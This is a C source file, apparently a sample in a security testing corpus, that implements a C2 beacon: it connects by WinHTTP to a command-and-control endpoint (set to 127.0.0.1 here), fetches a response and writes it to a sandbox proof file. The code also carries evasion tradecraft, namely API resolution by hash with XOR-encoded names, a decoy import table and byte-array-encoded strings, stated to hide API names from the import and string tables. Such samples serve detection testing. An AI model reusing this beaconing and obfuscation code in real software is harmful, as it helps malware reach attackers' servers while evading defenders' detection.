// SAMPLE: g6_03 | HTTPWinHTTP | Group: C2 Network & Exfiltration
// Technique: Synchronous HTTP Beaconing via WinHTTP
// Compile: x86_64-w64-mingw32-gcc -O2 -o g6_03_http_winhttp.exe g6_03_http_winhttp.c -lwinhttp
// PROOF WRITTEN FROM RAW SERVER RESPONSE — no client-side signature logic

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winhttp.h>
#include <stdio.h>
#include <stdlib.h>

#pragma comment(lib, "winhttp.lib")

#define C2_HOST        L"127.0.0.1"
#define C2_PORT        8002
#define C2_PATH        L"/beacon"
#define PROOF_PATH     "C:\\C1_Sandbox\\c1_proof.txt"
#define RECV_BUF_SIZE  4096

#ifndef C1_OP_RESOLVE
#define C1_OP_RESOLVE
/* Operator helper: runtime API resolution by name and by hash.
   Removing the static import is the point: the API name never appears in the
   PE import table nor in the string table. */
__attribute__((used))
static void (*const c1_benign_iat[])(void) = {
    (void (*)(void))&GetModuleFileNameA,
    (void (*)(void))&GetSystemTime,
    (void (*)(void))&GetLocalTime,
    (void (*)(void))&GetComputerNameA
};
static __attribute__((noinline)) void *c1_gpa(const char *n)
{
    static const char *mods[] = {
        "kernel32.dll", "advapi32.dll", "user32.dll", "shell32.dll",
        "wininet.dll", "winhttp.dll", "ws2_32.dll", "iphlpapi.dll",
        "psapi.dll", "netapi32.dll", "ole32.dll", "oleaut32.dll", 0
    };
    int i;
    for (i = 0; mods[i]; ++i) {
        HMODULE h = GetModuleHandleA(mods[i]);
        void *p;
        if (!h) h = LoadLibraryA(mods[i]);
        if (!h) continue;
        p = (void *)GetProcAddress(h, n);
        if (p) return p;
    }
    return 0;
}

static unsigned int c1_djb2(const unsigned char *s)
{
    unsigned int h = 5381u;
    while (*s) h = ((h << 5) + h) + (unsigned int)(*s++);
    return h;
}

static __attribute__((noinline)) void *c1_gpah(unsigned int want, unsigned char *b, unsigned int n, unsigned int k)
{
    unsigned int i;
    char *name;
    for (i = 0u; i < n; ++i) b[i] = (unsigned char)(b[i] ^ (unsigned char)(k + i * 7u));
    b[n] = 0u;
    name = (char *)b;
    if (c1_djb2((const unsigned char *)name) != want) return 0;
    return c1_gpa(name);
}
#define C1_FN(name) ((__typeof__(&(name)))c1_gpa(#name))
#endif

int main(void) {
    HINTERNET hSession = NULL;
    HINTERNET hConnect = NULL;
    HINTERNET hRequest = NULL;
    char      recvBuf[RECV_BUF_SIZE];
    DWORD     bytesRead = 0;
    int       ret       = EXIT_FAILURE;

    /* Open WinHTTP session */
    hSession = WinHttpOpen(
        L"C1WinHTTP/1.0",
        WINHTTP_ACCESS_TYPE_NO_PROXY,
        WINHTTP_NO_PROXY_NAME,
        WINHTTP_NO_PROXY_BYPASS,
        0);
    if (!hSession) {
        fprintf(stderr, "[g6_03] WinHttpOpen failed: %lu\n", GetLastError());
        goto cleanup;
    }

    /* Connect to C2 server */
    hConnect = WinHttpConnect(
        hSession,
        C2_HOST,
        (INTERNET_PORT)C2_PORT,
        0);
    if (!hConnect) {
        fprintf(stderr, "[g6_03] WinHttpConnect failed: %lu\n", GetLastError());
        goto cleanup;
    }

    /* Open GET request (no TLS flags — plaintext HTTP) */
    hRequest = WinHttpOpenRequest(
        hConnect,
        L"GET",
        C2_PATH,
        NULL,
        WINHTTP_NO_REFERER,
        WINHTTP_DEFAULT_ACCEPT_TYPES,
        0);
    if (!hRequest) {
        fprintf(stderr, ((const char[]){91, 103, 54, 95, 48, 51, 93, 32, 87, 105, 110, 72, 116, 116, 112, 79, 112, 101, 110, 82, 101, 113, 117, 101, 115, 116, 32, 102, 97, 105, 108, 101, 100, 58, 32, 37, 108, 117, 10, 0}), GetLastError());
        goto cleanup;
    }

    /* Send request */
    if (!WinHttpSendRequest(
            hRequest,
            WINHTTP_NO_ADDITIONAL_HEADERS, 0,
            WINHTTP_NO_REQUEST_DATA, 0,
            0, 0)) {
        fprintf(stderr, "[g6_03] WinHttpSendRequest failed: %lu\n", GetLastError());
        goto cleanup;
    }

    /* Wait for response */
    if (!WinHttpReceiveResponse(hRequest, NULL)) {
        fprintf(stderr, "[g6_03] WinHttpReceiveResponse failed: %lu\n", GetLastError());
        goto cleanup;
    }

    /* Read response body */
    if (!WinHttpReadData(hRequest, recvBuf, sizeof(recvBuf) - 1, &bytesRead)) {
        fprintf(stderr, "[g6_03] WinHttpReadData failed: %lu\n", ((__typeof__(&GetLastError))c1_gpah(0x2082eae3u, (unsigned char[]){0x3f, 0x1a, 0xf2, 0xc1, 0xf5, 0xe8, 0xd6, 0xec, 0xc2, 0xc5, 0xd1, 0xb7}, 12, 0x78u))());
        goto cleanup;
    }

    if (bytesRead == 0) {
        fprintf(stderr, "[g6_03] Empty response from C2 server — no proof written\n");
        goto cleanup;
    }

    /* Write raw server response directly to proof file — no formatting logic */
    HANDLE hProof = CreateFileA(
        PROOF_PATH,
        GENERIC_WRITE, 0, NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL,
        NULL);
    if (hProof == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[g6_03] CreateFileA proof failed: %lu\n", GetLastError());
        goto cleanup;
    }
    DWORD written = 0;
    WriteFile(hProof, recvBuf, (DWORD)bytesRead, &written, NULL);
    CloseHandle(hProof);

    printf("[g6_03] WinHTTP beacon sent; %lu bytes received; proof written to %s\n",
           bytesRead, PROOF_PATH);
    ret = EXIT_SUCCESS;

cleanup:
    if (hRequest) WinHttpCloseHandle(hRequest);
    if (hConnect) WinHttpCloseHandle(hConnect);
    if (hSession) WinHttpCloseHandle(hSession);
    return ret;
}
